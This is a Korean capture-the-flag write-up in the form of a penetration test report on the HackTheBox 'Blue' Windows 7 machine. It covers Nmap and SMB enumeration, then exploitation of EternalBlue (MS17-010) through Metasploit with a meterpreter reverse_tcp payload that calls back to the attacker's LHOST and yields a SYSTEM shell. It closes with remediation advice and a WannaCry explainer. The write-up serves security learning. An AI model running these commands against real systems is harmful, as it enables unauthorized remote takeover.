---
title: HTB_BLUE_windows
date: 2026-12-05 10:00:00 +0900
categories:
  - HTB
  - Report
tags:
  - windows
  - smb
  - eternalblue
  - ms17-010
  - cve-2017-0144
  - metasploit
toc: true
---


대상 IP: 10.129.143.198
날짜: 2026.12.05

---

## 1.0 Report – High-Level Summary

HTB_Blue(10.129.143.198)를 대상으로 모의해킹을 수행하였다. 대상 시스템은 Windows 7 Professional SP1(NT 6.1, HARIS-PC)로, 135, 139, 445번 SMB 관련 포트가 개방되어 있었고 **SMBv1의 메시지 서명(message signing)이 비활성화**되어 있었다. Windows 7과 SMBv1의 공통 공개 취약점을 조사한 결과, **SMBv1 구현의 버퍼 오버플로우 취약점인 EternalBlue(MS17-010 / CVE-2017-0144)** 를 확인했다.

Metasploit의 `ms17_010_eternalblue` 모듈로 대상을 공격하여 인증 없이 원격 코드 실행에 성공하였으며, Exploit 성공 시점에 이미 `NT AUTHORITY\SYSTEM` 권한의 Meterpreter 셸을 획득하였다. 별도의 권한 상승 절차 없이 최초 접근과 동시에 시스템 최고 권한을 확보하였고, `C:\Users\Administrator\Desktop\root.txt`와 `C:\Users\haris\Desktop\user.txt`에서 플래그를 모두 확인하였다.

### 1.1 Report – Recommendations

| 취약점                                    | 조치 방안                                        |
| -------------------------------------- | -------------------------------------------- |
| EternalBlue (MS17-010 / CVE-2017-0144) | MS17-010 보안 패치를 즉시 적용                        |
| SMBv1 프로토콜 사용 및 서명 비활성화                | SMBv1을 완전히 비활성화하고 SMBv2/3로 전환, 메시지 서명 강제     |
| 지원 종료(EOL) OS 운영 (Windows 7)           | 지원되는 최신 OS로 교체                               |
| SMB 서비스의 외부 노출                         | 445/139 등 SMB 포트의 외부 접근을 방화벽으로 차단하고 내부망으로 제한 |

---

## 2.0 Report – Methodologies

본 평가는 정보 수집(Information Gathering) → 서비스 열거(Service Enumeration) → 침투(Penetration) 순의 표준 방법론에 따라 수행하였다.

### 2.1 Report – Information Gathering

#### Execution

대상 시스템의 개방된 포트와 서비스 버전을 식별하고 공격표면을 확인하기 위해 Nmap을 사용하였다.
```
#빠른 스캔
nmap -p- --min-rate=5000 -T4 -oN nmap/scan01.txt 10.129.143.198

#정밀 스캔
nmap -sC -sV -p 135,139,445 -oN nmap/scan02.txt 10.129.143.198
```

- `nmap -p- --min-rate=5000 -T4` : 전체 TCP 포트에 대한 포트 스캔으로 숨겨진 서비스를 포함한 전체 공격 표면을 파악한다. `--min-rate=5000`으로 초당 최소 패킷 전송량을 보장하고 `-T4` 타이밍 템플릿으로 스캔 시간을 단축한다.
- `nmap -sC -sV -p 135,139,445` : 열린 포트(135, 139, 445)를 대상으로 NSE 스크립트와 서비스 버전 탐지를 수행한다.

#### Result

```
#빠른 스캔 결과
Warning: 10.129.143.198 giving up on port because retransmission cap hit (6).
Nmap scan report for 10.129.143.198
Host is up (0.22s latency).
Not shown: 64296 closed tcp ports (reset), 1230 filtered tcp ports (no-response)
PORT      STATE SERVICE
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
49152/tcp open  unknown
49153/tcp open  unknown
49154/tcp open  unknown
49155/tcp open  unknown
49156/tcp open  unknown
49157/tcp open  unknown    
```
```
#정밀 스캔 결과
PORT    STATE SERVICE      VERSION
135/tcp open  msrpc        Microsoft Windows RPC
139/tcp open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp open  microsoft-ds Windows 7 Professional 7601 Service Pack 1 microsoft-ds (workgroup: WORKGROUP)
Service Info: Host: HARIS-PC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-os-discovery: 
|   OS: Windows 7 Professional 7601 Service Pack 1 (Windows 7 Professional 6.1)
|   Computer name: haris-PC
|   NetBIOS computer name: HARIS-PC\x00
|   Workgroup: WORKGROUP\x00
| smb2-security-mode: 
|   2.1: 
|_    Message signing enabled but not required    <--[SMBv2 서명 미강제]
| smb-security-mode: 
|   account_used: guest
|_  message_signing: disabled (dangerous, but default)    <--[SMBv1 서명 꺼짐]
```

#### Analysis

| PORT | STATE | SERVICE      | VERSION                       |
| ---- | ----- | ------------ | ----------------------------- |
| 135  | open  | msrpc        | Microsoft Windows RPC         |
| 139  | open  | netbios-ssn  | Microsoft Windows netbios-ssn |
| 445  | open  | microsoft-ds | Windows 7 Professional 7601   |

| 항목            | 값                                                   |
| ------------- | --------------------------------------------------- |
| OS            | Windows 7 Professional 7601 Service Pack 1 (NT 6.1) |
| Computer name | haris-PC                                            |
| Workgroup     | WORKGROUP\x00                                       |
> 분석: 스캔 결과, 대상 시스템이 Windows 7 Professional 7601 SP1(NT 6.1)이며 컴퓨터 이름(HARIS-PC)과 Workgroup(WORKGROUP) 정보도 함께 확인할 수 있었다.
> 대상 OS는 2009년 출시된 운영체제로, 현재 공식 지원이 종료된 상태이며 지원이 종료된 OS는 이후 발견되는 취약점에 대한 보안 패치를 받을 수 없으므로, 공개 취약점 조사의 대상으로 선정했다.
> 또한 smb-security-mode 및 smb2-security-mode 스크립트 결과, SMBv2의 message signing은 "enabled but not required"로 서명이 강제되지 않는 상태였으며, SMBv1의 경우 "disabled"로 서명 기능 자체가 꺼져 있음을 확인하였다. 
>특히 Nmap 자체 출력에서도 이 SMBv1 disabled 항목을 "dangerous, but default"로 표기하고 있었다.
> 135, 139, 445번 포트가 모두 개방되어 있고 SMB 관련 서비스가 운영되고 있다는 점, SMBv1의 message signing이 비활성화되어 있다는 점을 종합하여 SMB 서비스를 핵심 공격 표면으로 판단하였다. 수집한 정보를 바탕으로 SMB 접속 가능 여부와 공유 목록 확인을 진행하였다.

### 2.2 Report – Service Enumeration

#### Execution

```
# RPC 레벨 열거 시도
rpcclient -U "" -N 10.129.143.198
rpcclient $> enumdomusers
rpcclient $> srvinfo

# 공유 목록 확인
smbclient -L //10.129.143.198 -N

# 각 공유별 접근 테스트
smbclient //10.129.143.198/IPC$ -U
smbclient //10.129.143.198/ADMIN$ -N
smbclient //10.129.143.198/C$ -N
smbclient //10.129.143.198/Share -N
smbclient //10.129.143.198/Users -N

# 취약점 조사
searchsploit windows 7 smb
```

#### Result

SMB 열거
![](/assets/img/blue/01_SMB.png)
![](/assets/img/blue/02_SMB.png)
![](/assets/img/blue/03_SMB.png)

```
#rpcclient  <--[RPC 레벨 열거 거부]
rpcclient $> enumdomusers
do_cmd: Could not initialise samr. Error was NT_STATUS_ACCESS_DENIED
rpcclient $> srvinfo
do_cmd: Could not initialise srvsvc. Error was NT_STATUS_ACCESS_DENIED

#smbclient -L  <--[공유 목록]
        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        Share           Disk
        Users           Disk
Reconnecting with SMB1 for workgroup listing.
Unable to connect with SMB1 -- no workgroup available  <--[SMB1 워크그룹 조회 실패]

#IPC$ (WORKGROUP\root)
smb: \> dir
NT_STATUS_INVALID_PARAMETER listing \*

#ADMIN$ / C$  <--[접근 거부]
tree connect failed: NT_STATUS_ACCESS_DENIED

#Share  <--[접근 허용(비어 있음)]
smb: \> ls
  .    D    0  Fri Jul 14 22:48:44 2017
  ..   D    0  Fri Jul 14 22:48:44 2017

#Users  <--[접근 허용(기본 프로필만 존재)]
smb: \> ls
  Default   DHR  0  Tue Jul 14 16:07:31 2009
  Public    DR   0  Tue Apr 12 16:51:29 2011
```

#### Analysis

| VERSION   | EXPLOIT NAME | CVE       | EDB-ID |
| --------- | ------------ | --------- | ------ |
| Windows 7 | Eternal Blue | 2017-0144 | 42030  |

rpcclient를 통한 RPC 레벨 정보 열거를 시도하였으나, 사용자 계정 열거(`enumdomusers`)와 서버 정보 조회(`srvinfo`)는 각각 `NT_STATUS_ACCESS_DENIED`로 거부되었다. 이를 통해 익명 세션은 SMB 세션 수립까지는 허용되지만, RPC 기반 시스템 정보 열거에는 별도의 접근 제어가 적용되어 있음을 확인하였다.

이어서 smbclient를 통해 파일 공유 수준의 접근 가능 여부를 공유별로 확인하였다. 공유 목록 조회 결과 `ADMIN$`, `C$`, `IPC$`와 같은 Windows 기본 숨김 공유 외에 `Share`, `Users`라는 비표준 공유가 추가로 확인되었다. `ADMIN$`과 `C$`는 모두 `NT_STATUS_ACCESS_DENIED`로 거부되어 관리용 공유에는 접근 제어가 정상 적용되어 있음을 확인하였고, `IPC$`는 `NT_STATUS_INVALID_PARAMETER`로 목록 조회가 불발되었다. 반면 `Share`와 `Users`는 익명 세션으로 읽기 접근이 허용되었다.

`Share` 공유는 비어 있었고, `Users` 공유의 하위 항목에는 `Default`, `Public` 폴더만 존재하였다. 두 폴더 모두 Windows가 자동 생성하는 템플릿/공용 프로필이며 `NTUSER.DAT` 등 기본 구조만 확인되어, 실제 사용자 자격증명이나 민감 정보로 이어지는 단서는 발견되지 않았다.

파일 공유를 통한 직접적인 자격증명 확보가 불발되어 SMB 서비스 자체에 알려진 공개 취약점이 존재하는지 조사하는 방향으로 전환하였다. `searchsploit windows 7 smb` 결과, `Windows 7` + `SMB` 조합에서 **EternalBlue(CVE-2017-0144, EDB-42030)** 를 확인하였다. `SMBv1` 프로토콜 구현에 존재하는 버퍼 오버플로우 취약점을 악용하여 원격 코드 실행을 가능하게 하는 취약점으로 원격 공격자가 특수하게 조작된 패킷을 전송하여 인증 없이 시스템 권한으로 임의 코드를 실행할 수 있다. 현재까지 가장 유력한 취약점으로 판단하여 침투 단계에서 이를 악용하기로 하였다.

**CVE-2017-0144 (EternalBlue, MS17-010)**
- Description: Microsoft SMBv1 서버가 특정 요청을 처리하는 과정의 버퍼 오버플로우로 인해, 원격 공격자가 조작된 패킷을 전송하여 인증 없이 임의 코드를 실행(RCE)할 수 있는 취약점이다. 커널 컨텍스트에서 실행되어 곧바로 SYSTEM 권한으로 이어진다.
- Prerequisites: SMBv1이 활성화된 미패치(MS17-010 미적용) Windows 시스템, 445/tcp 접근 가능.
- Reference: https://nvd.nist.gov/vuln/detail/CVE-2017-0144 , https://www.exploit-db.com/exploits/42030

### 2.3 Report – Penetration

**Vulnerability Exploited:** 
- EternalBlue — SMBv1 원격 코드 실행 (MS17-010 / CVE-2017-0144)

**System Vulnerable:** 
- HARIS-PC — Windows 7 Professional 7601 SP1 (NT 6.1), SMBv1 활성 / MS17-010(KB4012212) 패치 미적용

**Vulnerability Explanation:** 
- SMBv1 구현의 버퍼 오버플로우 취약점으로, 공격자가 조작된 SMB 패킷을 전송하면 커널 컨텍스트에서 임의 코드가 실행된다. 인증이 필요 없고 실행 즉시 SYSTEM 권한이 확보된다.

**Privilege Escalation Vulnerability:** 
- 해당 없음 — Exploit 성공 시점에 이미 `NT AUTHORITY\SYSTEM` 권한의 셸이 확보되어 별도의 권한 상승 절차가 필요하지 않았다.

**Vulnerability Fix:** 
- MS17-010 패치 적용, SMBv1 비활성화, SMB 포트 외부 노출 차단, EOL OS 교체.

**Severity(CVSS v3.1에 근거):** 
- Critical (CVSS v3.1 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` → 8.1) — 인증 없이 원격에서 SYSTEM 권한 코드 실행 가능.

#### 초기 침투 (Initial Access)

Metasploit의 `ms17_010_eternalblue` 모듈로 대상 시스템을 공격한다. EternalBlue는 커널 영역의 취약점을 악용하는 방식이므로 별도의 권한 상승 절차 없이 시스템 최고 권한인 SYSTEM 셸을 확보할 수 있다.

이번에는 `Metasploit`을 사용하여 취약점을 공격해보도록 하겠다.

```
# msfconsole
msf > search eternalblue
```
```
#모듈 선택 (0번)
0  exploit/windows/smb/ms17_010_eternalblue  2017-03-14  average  Yes  MS17-010 EternalBlue SMB Remote Windows Kernel Pool Corruption
```
![](/assets/img/blue/05_metasploit.png)

```
msf exploit(windows/smb/ms17_010_eternalblue) > set RHOST 10.129.146.7  <--[머신 리셋 후 재할당된 IP]
RHOST => 10.129.146.7
msf exploit(windows/smb/ms17_010_eternalblue) > set payload windows/x64/meterpreter/reverse_tcp
payload => windows/x64/meterpreter/reverse_tcp
msf exploit(windows/smb/ms17_010_eternalblue) > set LHOST 10.10.14.109
LHOST => 10.10.14.109
msf exploit(windows/smb/ms17_010_eternalblue) > run
```

#### Result

```
#exploit 실행 결과 (핵심 부분만 발췌)
[*] Started reverse TCP handler on 10.10.14.109:4444
[+] 10.129.146.7:445 - Host is likely VULNERABLE to MS17-010! - Windows 7 Professional 7601 Service Pack 1 x64 (64-bit)  <--[취약 버전 확인]
[+] 10.129.146.7:445 - The target is vulnerable.
[*] 10.129.146.7:445 - Connecting to target for exploitation.
[+] 10.129.146.7:445 - Connection established for exploitation.
[+] 10.129.146.7:445 - Target OS selected valid for OS indicated by SMB reply
[*] 10.129.146.7:445 - Trying exploit with 12 Groom Allocations.
[*] 10.129.146.7:445 - Sending all but last fragment of exploit packet
[*] 10.129.146.7:445 - Starting non-paged pool grooming
[+] 10.129.146.7:445 - Sending SMBv2 buffers
[+] 10.129.146.7:445 - Closing SMBv1 connection creating free hole adjacent to SMBv2 buffer.
[*] 10.129.146.7:445 - Sending final SMBv2 buffers.
[*] 10.129.146.7:445 - Sending last fragment of exploit packet!
[*] 10.129.146.7:445 - Receiving response from exploit packet
[+] 10.129.146.7:445 - ETERNALBLUE overwrite completed successfully (0xC000000D)!    <--[오버라이트 성공]
[*] 10.129.146.7:445 - Sending egg to corrupted connection.
[*] 10.129.146.7:445 - Triggering free of corrupted buffer.
[*] Sending stage (262332 bytes) to 10.129.146.7
[*] Meterpreter session 1 opened (10.10.14.109:4444 -> 10.129.146.7:49158) at 2026-12-10 03:45:42 +0900
[+] 10.129.146.7:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-WIN-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=
```
![](/assets/img/blue/07_msf_success.png)

> 분석: `ms17_010_eternalblue` 모듈에 대상(RHOST), 페이로드(x64 meterpreter reverse_tcp), 리스너(LHOST)를 설정하고 실행하자 대상이 MS17-010에 취약함을 확인(`Host is likely VULNERABLE`)한 뒤 `ETERNALBLUE overwrite completed successfully`와 함께 Meterpreter 세션이 연결되었다.

#### 권한 상승 (Privilege Escalation)

별도의 권한 상승 절차는 필요하지 않았다. EternalBlue는 커널 컨텍스트에서 실행되어 Exploit 성공 시점에 이미 `NT AUTHORITY\SYSTEM` 권한이 확보되었다.

```
meterpreter > sysinfo
Computer        : HARIS-PC
OS              : Windows 7 (6.1 Build 7601, Service Pack 1).
Architecture    : x64
System Language : en_GB
Domain          : WORKGROUP
Logged On Users : 1
Meterpreter     : x64/windows
```
```
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM  <--[최초 접근 시점에 이미 SYSTEM]
```

![](/assets/img/blue/08_inside_01.png)

**Proof:**

![](/assets/img/blue/09_root.png)
![](/assets/img/blue/10_user.png)
```
#root flag 
meterpreter > cd C:\Users\Administrator\Desktop
meterpreter > cat root.txt
<root flag 값>

#user flag
meterpreter > cd C:\Users\haris\Desktop
meterpreter > cat user.txt
<user flag 값>
```

### 2.4 Report – House Cleaning

본 침투테스트에서는 User/Root 플래그 확보를 목표로 하였으며, 추가적인 지속성(persistence) 확보나 횡적 이동(lateral movement), 신규 계정 생성은 수행하지 않았다. SYSTEM 권한으로 대상 시스템의 OS 버전(`sysinfo`)과 플래그 위치를 확인하고 종료하였으며, 추가적인 공격 표면은 탐색하지 않았다.

---

## Debrief (참고용)

- **레거시 프로토콜(SMBv1)의 위험성**: 2017년 공개된 EternalBlue가 패치되지 않은 채 운영되면, 인증 절차 자체를 거치지 않고 원격에서 SYSTEM 권한을 탈취당할 수 있다. SMBv1은 비활성화를 원칙으로 한다.(레퍼런스: https://techcommunity.microsoft.com/blog/filecab/stop-using-smb1/425858)
- **보안 패치 관리의 중요성:** 보안 패치를 제때 적용하지 않은 시스템은 이미 공개된 취약점만으로도 공격자에게 완전 장악될 수 있다. 따라서 최신 보안 업데이트를 신속하고 꾸준히 적용해야 한다.
- **SMB 서명·공유 열거의 의미**: message signing 비활성화와 익명 세션 허용 여부는 SMB 공격 표면 판단의 핵심 단서이다. 이러한 열거 과정을 통해 서비스 자체의 공개 취약점 조사의 범위를 좀 더 좁힐 수 있다.
- **커널 익스플로잇과 권한**: EternalBlue처럼 커널 영역에서 실행되는 RCE는 별도 권한 상승 없이 즉시 SYSTEM으로 이어진다.

### Eternal Blue와 Wanna Cry의 차이

EternalBlue를 조사하던 중, 이 exploit이 실제로 악용된 사례로 WannaCry가 소개된 것을 알게 되었다. 여기서는 이 둘의 관계를 간단히 알아보도록 하겠다.

EternalBlue는 윈도우 SMBv1의 취약점(CVE-2017-0144)을 공격하는 exploit이고, WannaCry는 이를 활용해 전파된 ransomware이다. EternalBlue가 공개되고 약 한 달 뒤인 2017년 5월, WannaCry가 등장해 전 세계로 확산되었다.

WannaCry의 공격 과정에서 둘은 다음과 같이 연결된다.

1. 445번 포트가 열려 있는 취약한 시스템을 탐색한다.
2. EternalBlue를 이용해 사용자의 클릭이나 파일 실행 없이 원격으로 침투한다.
3. 백도어인 DoublePulsar 등을 통해 악성코드를 설치한다.
4. 파일을 암호화하고 금전을 요구하는 한편, 같은 방식으로 다른 시스템을 찾아 스스로 전파된다(worm).

이 과정은 MS17-010 보안 패치가 적용되지 않은 시스템을 대상으로 하므로, 해당 패치를 적용하면 EternalBlue를 통한 침투와 WannaCry의 자동 전파를 막을 수 있다.

따라서 EternalBlue는 하나의 침투 수단이며, WannaCry는 그 수단을 활용한 ransomware라고 할 수 있다. EternalBlue를 사용한 다른 악성코드로는 NotPetya와 Adylkuzz가 있다.